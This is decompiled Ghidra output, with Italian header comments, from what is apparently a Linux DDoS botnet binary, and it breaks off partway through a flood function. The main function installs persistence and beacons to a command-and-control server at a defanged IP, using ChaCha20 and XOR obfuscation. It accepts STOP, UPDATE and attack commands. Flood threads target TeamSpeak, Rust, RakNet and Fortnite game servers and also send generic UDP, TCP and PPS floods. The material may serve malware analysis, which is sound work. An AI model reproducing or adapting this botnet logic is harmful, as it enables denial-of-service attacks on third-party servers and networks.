// Ripulito: 31 funzioni su 254 (simboli del binario); avvisi di Ghidra rimossi.
// Selezione automatica: il dump completo resta nella cronologia git e nell'archivio locale.

// Function: main @ 001010c0

void main(void)

{
  char cVar1;
  uint uVar2;
  int __fd;
  int iVar3;
  uint uVar4;
  size_t sVar5;
  size_t sVar6;
  ssize_t sVar7;
  long lVar8;
  byte *pbVar9;
  undefined4 uVar10;
  long lVar11;
  long in_FS_OFFSET;
  undefined4 local_8c0;
  undefined4 local_8bc;
  undefined8 local_8b8;
  undefined4 local_8b0;
  sockaddr local_8a8;
  utsname local_898;
  char local_708 [8];
  char acStack_700 [8];
  undefined1 local_6f8 [32];
  char local_6d8 [32];
  char local_6b8 [8];
  char acStack_6b0 [8];
  char local_6a8 [8];
  char acStack_6a0 [8];
  undefined4 local_698;
  byte local_688 [64];
  undefined1 local_648 [512];
  undefined4 local_448;
  short local_444;
  undefined8 local_40;
  
  uVar10 = 0x15b6;
  uVar2 = 0;
  local_40 = *(undefined8 *)(in_FS_OFFSET + 0x28);
  install_persistence();
  local_698 = 0x65;
  local_8b0 = 0x1eda;
  local_8b8 = DAT_001154a0;
  local_6b8[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x10];
  local_6b8[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x11];
  local_6b8[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x12];
  local_6b8[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x13];
  local_6b8[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x14];
  local_6b8[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x15];
  local_6b8[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x16];
  local_6b8[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x17];
  acStack_6b0[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x18];
  acStack_6b0[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x19];
  acStack_6b0[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1a];
  acStack_6b0[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1b];
  acStack_6b0[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1c];
  acStack_6b0[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1d];
  acStack_6b0[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1e];
  acStack_6b0[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1f];
  local_6a8[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x20];
  local_6a8[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x21];
  local_6a8[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x22];
  local_6a8[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x23];
  local_6a8[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x24];
  local_6a8[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x25];
  local_6a8[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x26];
  local_6a8[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x27];
  acStack_6a0[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x28];
  acStack_6a0[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x29];
  acStack_6a0[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2a];
  acStack_6a0[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2b];
  acStack_6a0[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2c];
  acStack_6a0[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2d];
  acStack_6a0[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2e];
  acStack_6a0[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2f];
  local_708[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x30];
  local_708[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x31];
  local_708[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x32];
  local_708[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x33];
  local_708[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x34];
  local_708[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x35];
  local_708[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x36];
  local_708[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x37];
  acStack_700[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x38];
  acStack_700[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x39];
  acStack_700[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3a];
  acStack_700[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3b];
  acStack_700[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3c];
  acStack_700[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3d];
  acStack_700[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3e];
  acStack_700[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3f];
  do {
    __fd = socket(2,1,0);
    if (__fd < 0) {
LAB_001011d0:
      sleep(5);
    }
    else {
      local_8a8.sa_data[0] = '\0';
      local_8a8.sa_data[1] = '\0';
      local_8a8.sa_data[2] = '\0';
      local_8a8.sa_data[3] = '\0';
      local_8a8.sa_data[4] = '\0';
      local_8a8.sa_data[5] = '\0';
      local_8a8.sa_family = 2;
      local_8a8.sa_data[6] = '\0';
      local_8a8.sa_data[7] = '\0';
      local_8a8.sa_data[8] = '\0';
      local_8a8.sa_data[9] = '\0';
      local_8a8.sa_data[10] = '\0';
      local_8a8.sa_data[0xb] = '\0';
      local_8a8.sa_data[0xc] = '\0';
      local_8a8.sa_data[0xd] = '\0';
      local_8a8.sa_data._0_2_ = htons((uint16_t)uVar10);
      iVar3 = inet_pton(2,"2.26.252[.]209",local_8a8.sa_data + 2);
      if (iVar3 < 1) {
        close(__fd);
        goto LAB_001011d0;
      }
      iVar3 = connect(__fd,&local_8a8,0x10);
      if (iVar3 < 0) {
        close(__fd);
        sleep(2);
      }
      else {
        pthread_mutex_lock((pthread_mutex_t *)sock_lock);
        global_c2_sock = __fd;
        pthread_mutex_unlock((pthread_mutex_t *)sock_lock);
        iVar3 = uname(&local_898);
        if (iVar3 == 0) {
          snprintf((char *)local_688,0x3e,"%s",local_898.machine);
        }
        sVar5 = strlen((char *)local_688);
        *(undefined2 *)(local_688 + sVar5) = DAT_001154e8;
        sVar5 = strlen((char *)local_688);
        chacha20_encrypt_stream(local_688,sVar5,local_6b8,local_708,1);
        if ((sVar5 != 0) && (local_688[0] = local_688[0] ^ 0x50, sVar5 != 1)) {
          sVar6 = 1;
          pbVar9 = local_688;
          do {
            cVar1 = (char)sVar6;
            pbVar9 = pbVar9 + 1;
            uVar4 = (uint)sVar6;
            sVar6 = sVar6 + 1;
            *pbVar9 = (*pbVar9 ^ local_6b8[uVar4 & 0x1f] + cVar1) + cVar1 * '\x03';
          } while (sVar5 != sVar6);
        }
        sVar5 = strlen((char *)local_688);
        send(__fd,local_688,sVar5,0x4000);
        while( true ) {
          sVar7 = recv(__fd,&local_448,0x3ff,0);
          iVar3 = (int)sVar7;
          if (iVar3 < 1) break;
          local_448 = local_448 ^ 0x50;
          lVar11 = (long)iVar3;
          if (iVar3 != 1) {
            lVar8 = 1;
            pbVar9 = (byte *)&local_448;
            do {
              pbVar9 = pbVar9 + 1;
              uVar4 = (uint)lVar8;
              cVar1 = (char)lVar8;
              lVar8 = lVar8 + 1;
              *pbVar9 = local_6b8[uVar4 & 0x1f] + cVar1 ^ *pbVar9 + cVar1 * -3;
            } while (lVar11 != lVar8);
          }
          chacha20_encrypt_stream(&local_448,lVar11,local_6b8,local_708,1);
          *(undefined1 *)((long)&local_448 + lVar11) = 0;
          if (local_448 == 0x504f5453) {
            pthread_mutex_lock((pthread_mutex_t *)attack_lock);
            attack_running = 0;
            pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
          }
          else if ((local_448 == 0x41445055) && (local_444 == 0x4554)) {
            iVar3 = sscanf((char *)&local_448,"UPDATE %s",local_648);
            if (iVar3 == 1) {
              handle_update(local_648);
            }
          }
          else {
            iVar3 = sscanf((char *)&local_448,"%d %s %s %s %d",&local_8c0,local_6f8,local_648,
                           local_6d8,&local_8bc);
            if (4 < iVar3) {
              uVar4 = atoi(local_6d8);
              start_attack(local_8c0,local_6f8,local_648,uVar4 & 0xffff,local_8bc);
            }
          }
        }
        pthread_mutex_lock((pthread_mutex_t *)sock_lock);
        global_c2_sock = 0xffffffff;
        pthread_mutex_unlock((pthread_mutex_t *)sock_lock);
        close(__fd);
        sleep(3);
      }
    }
    uVar2 = (uVar2 + 1) % 3;
    uVar10 = *(undefined4 *)((long)&local_8b8 + (long)(int)uVar2 * 4);
  } while( true );
}

// Function: ts3_flood_thread @ 00101a40

undefined8 ts3_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  time_t tVar4;
  time_t tVar5;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_5c;
  sockaddr local_58;
  undefined8 local_3c;
  undefined4 local_34;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_5c);
  if (iVar3 == 0) {
    local_5c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x2703;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_58.sa_data[0] = '\0';
    local_58.sa_data[1] = '\0';
    local_58.sa_data[2] = '\0';
    local_58.sa_data[3] = '\0';
    local_58.sa_data[4] = '\0';
    local_58.sa_data[5] = '\0';
    local_58.sa_family = 2;
    local_58.sa_data[6] = '\0';
    local_58.sa_data[7] = '\0';
    local_58.sa_data[8] = '\0';
    local_58.sa_data[9] = '\0';
    local_58.sa_data[10] = '\0';
    local_58.sa_data[0xb] = '\0';
    local_58.sa_data[0xc] = '\0';
    local_58.sa_data[0xd] = '\0';
    local_58.sa_data._0_2_ = htons(__hostshort);
    local_34 = 0x4030201;
    local_58.sa_data[2] = (undefined1)local_5c.s_addr;
    local_58.sa_data[3] = local_5c.s_addr._1_1_;
    local_58.sa_data[4] = local_5c.s_addr._2_1_;
    local_58.sa_data[5] = local_5c.s_addr._3_1_;
    local_3c = 0x74696e69335354;
    tVar4 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar5 = time((time_t *)0x0);
      if (iVar1 + tVar4 <= tVar5) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      sendto(iVar3,&local_3c,0xc,0,&local_58,0x10);
    }
    close(iVar3);
  }
  free(param_1);
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
  __stack_chk_fail();
}

// Function: rust_flood_thread @ 00101bb0

undefined8 rust_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  time_t tVar4;
  time_t tVar5;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_5c;
  sockaddr local_58;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined1 local_38;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_5c);
  if (iVar3 == 0) {
    local_5c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x6d6f;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_58.sa_data[0] = '\0';
    local_58.sa_data[1] = '\0';
    local_58.sa_data[2] = '\0';
    local_58.sa_data[3] = '\0';
    local_58.sa_data[4] = '\0';
    local_58.sa_data[5] = '\0';
    local_58.sa_family = 2;
    local_58.sa_data[6] = '\0';
    local_58.sa_data[7] = '\0';
    local_58.sa_data[8] = '\0';
    local_58.sa_data[9] = '\0';
    local_58.sa_data[10] = '\0';
    local_58.sa_data[0xb] = '\0';
    local_58.sa_data[0xc] = '\0';
    local_58.sa_data[0xd] = '\0';
    local_58.sa_data._0_2_ = htons(__hostshort);
    local_38 = 5;
    local_48 = DAT_00115390;
    uStack_40 = _DAT_00115398;
    local_58.sa_data[2] = (undefined1)local_5c.s_addr;
    local_58.sa_data[3] = local_5c.s_addr._1_1_;
    local_58.sa_data[4] = local_5c.s_addr._2_1_;
    local_58.sa_data[5] = local_5c.s_addr._3_1_;
    tVar4 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar5 = time((time_t *)0x0);
      if (iVar1 + tVar4 <= tVar5) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      sendto(iVar3,&local_48,0x11,0,&local_58,0x10);
    }
    close(iVar3);
  }
  free(param_1);
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
  __stack_chk_fail();
}

// Function: raknet_flood_thread @ 00101d10

undefined8 raknet_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  time_t tVar4;
  time_t tVar5;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_6c;
  sockaddr local_68;
  undefined8 local_58;
  undefined8 uStack_50;
  undefined8 local_48;
  undefined8 local_40;
  undefined1 local_38;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_6c);
  if (iVar3 == 0) {
    local_6c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x4abc;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_68.sa_data[0] = '\0';
    local_68.sa_data[1] = '\0';
    local_68.sa_data[2] = '\0';
    local_68.sa_data[3] = '\0';
    local_68.sa_data[4] = '\0';
    local_68.sa_data[5] = '\0';
    local_68.sa_family = 2;
    local_68.sa_data[6] = '\0';
    local_68.sa_data[7] = '\0';
    local_68.sa_data[8] = '\0';
    local_68.sa_data[9] = '\0';
    local_68.sa_data[10] = '\0';
    local_68.sa_data[0xb] = '\0';
    local_68.sa_data[0xc] = '\0';
    local_68.sa_data[0xd] = '\0';
    local_68.sa_data._0_2_ = htons(__hostshort);
    local_48 = 1;
    local_40 = 0;
    local_68.sa_data[2] = (undefined1)local_6c.s_addr;
    local_68.sa_data[3] = local_6c.s_addr._1_1_;
    local_68.sa_data[4] = local_6c.s_addr._2_1_;
    local_68.sa_data[5] = local_6c.s_addr._3_1_;
    local_38 = 0;
    local_58 = DAT_00115390;
    uStack_50 = _DAT_00115398;
    tVar4 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar5 = time((time_t *)0x0);
      if (iVar1 + tVar4 <= tVar5) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      sendto(iVar3,&local_58,0x21,0,&local_68,0x10);
    }
    close(iVar3);
  }
  free(param_1);
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
  __stack_chk_fail();
}

// Function: tcp_flood_thread @ 00101e90

undefined8 tcp_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  time_t tVar3;
  time_t tVar4;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_5c;
  undefined8 local_58;
  undefined8 uStack_50;
  sockaddr local_48;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = inet_aton((char *)(param_1 + 9),&local_5c);
  if (iVar1 == 0) {
    local_5c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x1bb;
  }
  tVar3 = time((time_t *)0x0);
  iVar1 = param_1[0x2a];
  do {
    tVar4 = time((time_t *)0x0);
    if (iVar1 + tVar3 <= tVar4) {
LAB_00101f39:
      free(param_1);
      if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
        return 0;
      }
      __stack_chk_fail();
    }
    iVar2 = *param_1;
    pthread_mutex_lock((pthread_mutex_t *)attack_lock);
    if ((attack_running == 0) || (iVar2 != current_attack_id)) {
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      goto LAB_00101f39;
    }
    pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
    iVar2 = socket(2,1,0);
    if (-1 < iVar2) {
      local_48.sa_data[0] = '\0';
      local_48.sa_data[1] = '\0';
      local_48.sa_data[2] = '\0';
      local_48.sa_data[3] = '\0';
      local_48.sa_data[4] = '\0';
      local_48.sa_data[5] = '\0';
      local_48.sa_family = 2;
      local_48.sa_data[6] = '\0';
      local_48.sa_data[7] = '\0';
      local_48.sa_data[8] = '\0';
      local_48.sa_data[9] = '\0';
      local_48.sa_data[10] = '\0';
      local_48.sa_data[0xb] = '\0';
      local_48.sa_data[0xc] = '\0';
      local_48.sa_data[0xd] = '\0';
      local_48.sa_data._0_2_ = htons(__hostshort);
      local_58 = _DAT_001153a0;
      uStack_50 = _UNK_001153a8;
      local_48.sa_data[2] = (undefined1)local_5c.s_addr;
      local_48.sa_data[3] = local_5c.s_addr._1_1_;
      local_48.sa_data[4] = local_5c.s_addr._2_1_;
      local_48.sa_data[5] = local_5c.s_addr._3_1_;
      setsockopt(iVar2,1,0x15,&local_58,0x10);
      connect(iVar2,&local_48,0x10);
      close(iVar2);
    }
  } while( true );
}

// Function: pps_flood_thread @ 00102010

undefined8 pps_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  time_t tVar5;
  time_t tVar6;
  undefined1 *puVar7;
  undefined1 *puVar8;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_8c;
  sockaddr local_88;
  undefined1 local_78 [64];
  undefined1 local_38 [8];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_8c);
  if (iVar3 == 0) {
    local_8c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x50;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_88.sa_data[0] = '\0';
    local_88.sa_data[1] = '\0';
    local_88.sa_data[2] = '\0';
    local_88.sa_data[3] = '\0';
    local_88.sa_data[4] = '\0';
    local_88.sa_data[5] = '\0';
    local_88.sa_family = 2;
    local_88.sa_data[6] = '\0';
    local_88.sa_data[7] = '\0';
    local_88.sa_data[8] = '\0';
    local_88.sa_data[9] = '\0';
    local_88.sa_data[10] = '\0';
    local_88.sa_data[0xb] = '\0';
    local_88.sa_data[0xc] = '\0';
    local_88.sa_data[0xd] = '\0';
    local_88.sa_data._0_2_ = htons(__hostshort);
    local_88.sa_data[2] = (undefined1)local_8c.s_addr;
    local_88.sa_data[3] = local_8c.s_addr._1_1_;
    local_88.sa_data[4] = local_8c.s_addr._2_1_;
    local_88.sa_data[5] = local_8c.s_addr._3_1_;
    puVar7 = local_78;
    do {
      puVar8 = puVar7 + 1;
      uVar4 = xorshift32_state ^ xorshift32_state << 0xd;
      uVar4 = uVar4 >> 0x11 ^ uVar4;
      xorshift32_state = uVar4 << 5 ^ uVar4;
      *puVar7 = (char)xorshift32_state;
      puVar7 = puVar8;
    } while (local_38 != puVar8);
    tVar5 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar6 = time((time_t *)0x0);
      if (iVar1 + tVar5 <= tVar6) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      sendto(iVar3,local_78,0x40,0,&local_88,0x10);
    }
    close(iVar3);
  }
  free(param_1);
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
  __stack_chk_fail();
}

// Function: udp_flood_thread @ 001021e0

undefined8 udp_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  time_t tVar5;
  time_t tVar6;
  undefined1 *puVar7;
  undefined1 *puVar8;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_44c;
  sockaddr local_448;
  undefined1 local_438 [1024];
  undefined1 local_38 [8];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_44c);
  if (iVar3 == 0) {
    local_44c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x1bb;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_448.sa_data[0] = '\0';
    local_448.sa_data[1] = '\0';
    local_448.sa_data[2] = '\0';
    local_448.sa_data[3] = '\0';
    local_448.sa_data[4] = '\0';
    local_448.sa_data[5] = '\0';
    local_448.sa_family = 2;
    local_448.sa_data[6] = '\0';
    local_448.sa_data[7] = '\0';
    local_448.sa_data[8] = '\0';
    local_448.sa_data[9] = '\0';
    local_448.sa_data[10] = '\0';
    local_448.sa_data[0xb] = '\0';
    local_448.sa_data[0xc] = '\0';
    local_448.sa_data[0xd] = '\0';
    local_448.sa_data._0_2_ = htons(__hostshort);
    local_448.sa_data[2] = (undefined1)local_44c.s_addr;
    local_448.sa_data[3] = local_44c.s_addr._1_1_;
    local_448.sa_data[4] = local_44c.s_addr._2_1_;
    local_448.sa_data[5] = local_44c.s_addr._3_1_;
    puVar7 = local_438;
    do {
      puVar8 = puVar7 + 1;
      uVar4 = xorshift32_state ^ xorshift32_state << 0xd;
      uVar4 = uVar4 >> 0x11 ^ uVar4;
      xorshift32_state = uVar4 << 5 ^ uVar4;
      *puVar7 = (char)xorshift32_state;
      puVar7 = puVar8;
    } while (local_38 != puVar8);
    tVar5 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar6 = time((time_t *)0x0);
      if (iVar1 + tVar5 <= tVar6) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      sendto(iVar3,local_438,0x400,0,&local_448,0x10);
    }
    close(iVar3);
  }
  free(param_1);
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
  __stack_chk_fail();
}

// Function: udpbypass_thread @ 001023a0

undefined8 udpbypass_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  time_t tVar5;
  time_t tVar6;
  long *plVar7;
  long *plVar8;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_5bc;
  sockaddr local_5b8;
  long local_5a8 [175];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_5bc);
  if (iVar3 == 0) {
    local_5bc.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x1bb;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_5b8.sa_data[0] = '\0';
    local_5b8.sa_data[1] = '\0';
    local_5b8.sa_data[2] = '\0';
    local_5b8.sa_data[3] = '\0';
    local_5b8.sa_data[4] = '\0';
    local_5b8.sa_data[5] = '\0';
    local_5b8.sa_family = 2;
    local_5b8.sa_data[6] = '\0';
    local_5b8.sa_data[7] = '\0';
    local_5b8.sa_data[8] = '\0';
    local_5b8.sa_data[9] = '\0';
    local_5b8.sa_data[10] = '\0';
    local_5b8.sa_data[0xb] = '\0';
    local_5b8.sa_data[0xc] = '\0';
    local_5b8.sa_data[0xd] = '\0';
    local_5b8.sa_data._0_2_ = htons(__hostshort);
    local_5b8.sa_data[2] = (undefined1)local_5bc.s_addr;
    local_5b8.sa_data[3] = local_5bc.s_addr._1_1_;
    local_5b8.sa_data[4] = local_5bc.s_addr._2_1_;
    local_5b8.sa_data[5] = local_5bc.s_addr._3_1_;
    plVar7 = local_5a8;
    do {
      plVar8 = (long *)((long)plVar7 + 1);
      uVar4 = xorshift32_state ^ xorshift32_state << 0xd;
      uVar4 = uVar4 >> 0x11 ^ uVar4;
      xorshift32_state = uVar4 << 5 ^ uVar4;
      *(char *)plVar7 = (char)xorshift32_state;
      plVar7 = plVar8;
    } while (&local_30 != plVar8);
    tVar5 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar6 = time((time_t *)0x0);
      if (iVar1 + tVar5 <= tVar6) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      uVar4 = xorshift32_state << 0xd ^ xorshift32_state;
      uVar4 = uVar4 >> 0x11 ^ uVar4;
      xorshift32_state = uVar4 << 5 ^ uVar4;
      local_5a8[0]._0_1_ = (undefined1)xorshift32_state;
      sendto(iVar3,local_5a8,0x578,0,&local_5b8,0x10);
    }
    close(iVar3);
  }
  free(param_1);
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
  __stack_chk_fail();
}

// Function: fortnite_flood_thread @ 00102590

undefined8 fortnite_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  time_t tVar4;
  time_t tVar5;
  void *__buf;
  uint uVar6;
  uint16_t __hostshort;
  long lVar7;
  uint uVar8;
  long in_FS_OFFSET;
  in_addr local_5c;
  sockaddr local_58;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_5c);
  if (iVar3 == 0) {
    local_5c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 9000;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_58.sa_data[0] = '\0';
    local_58.sa_data[1] = '\0';
    local_58.sa_data[2] = '\0';
    local_58.sa_data[3] = '\0';
    local_58.sa_data[4] = '\0';
    local_58.sa_data[5] = '\0';
    local_58.sa_family = 2;
    local_58.sa_data[6] = '\0';
    local_58.sa_data[7] = '\0';
    local_58.sa_data[8] = '\0';
    local_58.sa_data[9] = '\0';
    local_58.sa_data[10] = '\0';
    local_58.sa_data[0xb] = '\0';
    local_58.sa_data[0xc] = '\0';
    local_58.sa_data[0xd] = '\0';
    local_58.sa_data._0_2_ = htons(__hostshort);
    local_58.sa_data[2] = (undefined1)local_5c.s_addr;
    local_58.sa_data[3] = local_5c.s_addr._1_1_;
    local_58.sa_data[4] = local_5c.s_addr._2_1_;
    local_58.sa_data[5] = local_5c.s_addr._3_1_;
    tVar4 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar5 = time((time_t *)0x0);
      if (tVar4 + iVar1 <= tVar5) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      uVar6 = xorshift32_state << 0xd ^ xorshift32_state;
      uVar6 = uVar6 >> 0x11 ^ uVar6;
      uVar6 = uVar6 << 5 ^ uVar6;
      uVar8 = uVar6 % 0x28b + 0x96;
      xorshift32_state = uVar6;
      __buf = (void *)malloc();
      if (__buf != (void *)0x0) {
        lVar7 = 0;
        do {
          uVar6 = uVar6 << 0xd ^ uVar6;
          uVar6 = uVar6 >> 0x11 ^ uVar6;
          uVar6 = uVar6 << 5 ^ uVar6;
          *(char *)((long)__buf + lVar7) = (char)uVar6;
          lVar7 = lVar7 + 1;
        } while ((int)lVar7 < (int)uVar8);
        xorshift32_state = uVar6;
        sendto(iVar3,__buf,(ulong)uVar8,0,&local_58,0x10);
        free();
